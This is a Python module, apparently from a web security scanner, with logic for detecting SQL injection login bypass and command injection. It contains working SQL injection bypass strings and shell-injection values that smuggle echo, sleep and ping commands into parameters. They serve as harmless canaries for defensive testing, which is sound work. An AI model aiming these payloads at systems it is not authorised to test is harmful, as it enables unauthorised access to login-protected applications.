"""Shared injection-probe logic for scanner + validator.

Auth-form SQLi bypass differential and command-injection canaries.
Pure functions only: the async scanner and the sync validators both
classify responses through here so a candidate and its proof use the
same oracle.

Auth bypass oracle (no credential guessing -- injection payloads
only, against a benign nonexistent identity):
  baseline  benign nonexistent user + benign password  -> denied
  true      comment-terminated OR probe                -> auth success
  false     same shape, false condition                -> denied again
Success is judged relative to the denied baseline (final URL after
redirects, denial/success markers, token JSON), never by a single
marker alone. An app that lets everyone in fails the baseline check;
a parameterized login fails the true check; a WAF/error page fails
the success check.
"""
from __future__ import annotations

import difflib
import html as html_module
import re
import urllib.parse
from typing import List, Optional, Tuple

# ---------------------------------------------------------------------------
# Auth-form SQLi bypass
# ---------------------------------------------------------------------------

AUTH_DENIAL_MARKERS = (
    "invalid credentials", "invalid username", "invalid user",
    "login failed", "log in failed", "authentication failed",
    "unauthorized", "access denied", "user not found",
    "username does not exist", "user does not exist", "no such user",
    "password is not correct", "invalid password", "incorrect password",
    "wrong password", "bad credentials", "login incorrect",
    '"status": "fail"', '"status":"fail"', '"status": "error"',
    '"status":"error"', '"success": false', '"success":false',
)

AUTH_SUCCESS_MARKERS = (
    "welcome", "dashboard", "sign off", "sign out", "log out",
    "logout", "my account", "logged in", "hello,",
)

_TOKEN_RE = re.compile(
    r'"(?:token|access_token|auth_token|session|auth|jwt)"\s*:',
    re.IGNORECASE)
_LOGIN_PATH_RE = re.compile(
    r"(?:login|log-in|signin|sign-in|sign_in|auth|doLogin)",
    re.IGNORECASE)
_PASSWORD_FIELD_RE = re.compile(r"pass|pwd|passcode", re.IGNORECASE)
_IDENTITY_FIELD_RE = re.compile(
    r"user|uid|login|email|e-mail|account|name|id$", re.IGNORECASE)
_ERROR_PAGE_MARKERS = (
    "bad request", "forbidden", "blocked", "request rejected",
    "not acceptable", "internal server error", "service unavailable",
)

# (true, false) comment-terminated OR pairs. The comment removes the
# password predicate; the false twin keeps every other byte shape.
AUTH_BYPASS_PAIRS: List[Tuple[str, str]] = [
    ("' OR 1=1--", "' OR 1=2--"),
    ("' OR '1'='1'--", "' OR '1'='2'--"),
    ("') OR ('1'='1'--", "') OR ('1'='2'--"),
    ('" OR 1=1--', '" OR 1=2--'),
    ("' OR 1=1#", "' OR 1=2#"),
]


def is_password_field(name: str) -> bool:
    return bool(_PASSWORD_FIELD_RE.search(name or ""))


def pick_auth_fields(param: str, all_params: dict,
                     path: str = "") -> Optional[Tuple[str, str]]:
    """(identity_field, password_field) if this looks like a login form.

    A password field among the form fields is the strongest signal;
    otherwise a login-ish path plus a user-ish parameter. Returns
    None for non-auth targets so credential probing never runs there.
    """
    fields = [str(k) for k in (all_params or {})]
    password = next((f for f in fields if is_password_field(f)), "")
    if not password and not (_LOGIN_PATH_RE.search(path or "")
                             and _IDENTITY_FIELD_RE.search(param or "")):
        return None
    identity_candidates = [
        f for f in fields
        if f != password
        and not re.search(r"csrf|xsrf|token", f, re.IGNORECASE)]
    identity = next(
        (f for f in identity_candidates
         if _IDENTITY_FIELD_RE.search(f)), "")
    if not identity:
        identity = param if param != password else (
            identity_candidates[0] if identity_candidates else param)
    return identity, password


class AuthResponse:
    """Minimal response shape for the auth oracle."""

    def __init__(self, status: int, final_url: str, body: str):
        self.status = status
        self.final_url = final_url or ""
        self.body = body or ""
        self._lower = self.body.lower()

    @property
    def path(self) -> str:
        return urllib.parse.urlparse(self.final_url).path or ""

    def has_denial(self) -> bool:
        return any(mk in self._lower for mk in AUTH_DENIAL_MARKERS)

    def has_success_marker(self) -> bool:
        return (any(mk in self._lower for mk in AUTH_SUCCESS_MARKERS)
                or bool(_TOKEN_RE.search(self.body)))

    def looks_denied(self) -> bool:
        if self.status in (400, 401, 403):
            return True
        if self.has_denial():
            return True
        # Re-rendered login form (password input) at a login-ish path.
        return bool(_LOGIN_PATH_RE.search(self.path)
                    and ('type="password"' in self._lower
                         or "type='password'" in self._lower))

    def is_success_vs(self, baseline: "AuthResponse") -> bool:
        if self.status not in (200, 201):
            return False
        if self.has_denial():
            return False
        if self.has_success_marker() and not baseline.has_success_marker():
            return True
        # Redirect differential: denied baseline lands on the login
        # page, the probe lands somewhere that is not a login page.
        if (self.path and baseline.path and self.path != baseline.path
                and not _LOGIN_PATH_RE.search(self.path)
                and (_LOGIN_PATH_RE.search(baseline.path)
                     or baseline.has_denial())):
            return True
        # SPA/JSON shape: same URL, denial text gone, body materially
        # different, and not an error/block page.
        if (baseline.has_denial()
                and not any(mk in self._lower
                            for mk in _ERROR_PAGE_MARKERS)
                and difflib.SequenceMatcher(
                    None, baseline.body[:2000],
                    self.body[:2000]).ratio() < 0.70):
            return True
        return False


def auth_bypass_confirmed(baseline: AuthResponse, true_resp: AuthResponse,
                          false_resp: AuthResponse) -> bool:
    """Full differential: denied -> success -> denied again."""
    if not baseline.looks_denied():
        return False  # already in / lets everyone in: unprovable here
    if not true_resp.is_success_vs(baseline):
        return False
    if false_resp.is_success_vs(baseline):
        return False  # control also succeeds: not injection proof
    # False control must resemble the denied baseline.
    return bool(false_resp.looks_denied()
                or false_resp.path == baseline.path
                or false_resp.status == baseline.status)


# ---------------------------------------------------------------------------
# Command injection canaries
# ---------------------------------------------------------------------------

def _cmdi_base(original: str) -> str:
    if (original and len(original) <= 64
            and not any(c in original for c in ";|&$`'\"<>")):
        return original
    return "127.0.0.1"


def cmdi_payloads(original: str, tok: str, a: int, b: int):
    """(style, payload, expected) output canaries.

    The expected arithmetic product is never literal in the payload,
    so verbatim/escaped reflection cannot satisfy it. Covers unquoted
    shell args, single/double-quoted contexts (``cat '<dir>/<x>'``),
    substitution, and Windows ``& echo`` with a random marker (the
    marker check strips payload reflections -- see
    :func:`cmdi_marker_present`).
    """
    base = _cmdi_base(original)
    expected = f"wrcmd{tok}{a * b}"
    echo = f"echo wrcmd{tok}$(( {a} * {b} ))"
    marker = f"wrcmd{tok}win"
    # One representative per syntax class first: an ignored parameter
    # can then bail after 4 probes instead of burning every style,
    # while a quoted-context sink still gets its class early.
    return [
        ("shell", f"{base}; {echo}", expected),
        ("quoted", f"{base}'; {echo}; echo '", expected),
        ("windows", f"{base} & echo {marker}", marker),
        ("eval", f"'wrcmd{tok}'+str({a}*{b})", expected),
        ("shell", f"{base} && {echo}", expected),
        ("shell", f"{base} | {echo}", expected),
        ("shell", f"$({echo})", expected),
        ("shell", f"`{echo}`", expected),
        ("shell", f"{base}\n{echo}", expected),
        ("quoted", f'{base}"; {echo}; echo "', expected),
        ("quoted", f"'; {echo}; echo '", expected),
        ("windows", f"{base} && echo {marker}", marker),
        ("eval", f"'wrcmd{tok}'+({a}*{b})", expected),
    ]


def cmdi_marker_present(body: str, payload: str, expected: str) -> bool:
    """Expected canary present as command output, not reflection.

    Strips the payload in raw, HTML-escaped and URL-encoded forms,
    then requires the marker outside an ``echo <marker>`` reflection.
    """
    if not body or expected not in body:
        return False
    cleaned = body
    for variant in (payload, html_module.escape(payload),
                    html_module.escape(payload, quote=True),
                    urllib.parse.quote(payload, safe=""),
                    urllib.parse.quote_plus(payload, safe="")):
        if variant:
            cleaned = cleaned.replace(variant, "")
    # A reflected `echo <marker>` (e.g. JSON-escaped quotes broke the
    # exact-strip) is not output; real output stands alone.
    cleaned = re.sub(r"echo\s+" + re.escape(expected), "", cleaned)
    return expected in cleaned


def cmdi_time_payloads(original: str, delay: int = 3):
    """(payload, control) sleep pairs for output-suppressed sinks.

    The control keeps the separator shape with a zero delay, so a
    merely slow endpoint or separator-triggered error path cannot
    satisfy the differential.
    """
    base = _cmdi_base(original)
    return [
        (f"{base}; sleep {delay}", f"{base}; sleep 0"),
        (f"{base} && sleep {delay}", f"{base} && sleep 0"),
        (f"{base}'; sleep {delay}; echo '",
         f"{base}'; sleep 0; echo '"),
        (f"$(sleep {delay})", "$(sleep 0)"),
        (f"{base} & ping -n {delay + 1} 127.0.0.1",
         f"{base} & ping -n 1 127.0.0.1"),
    ]
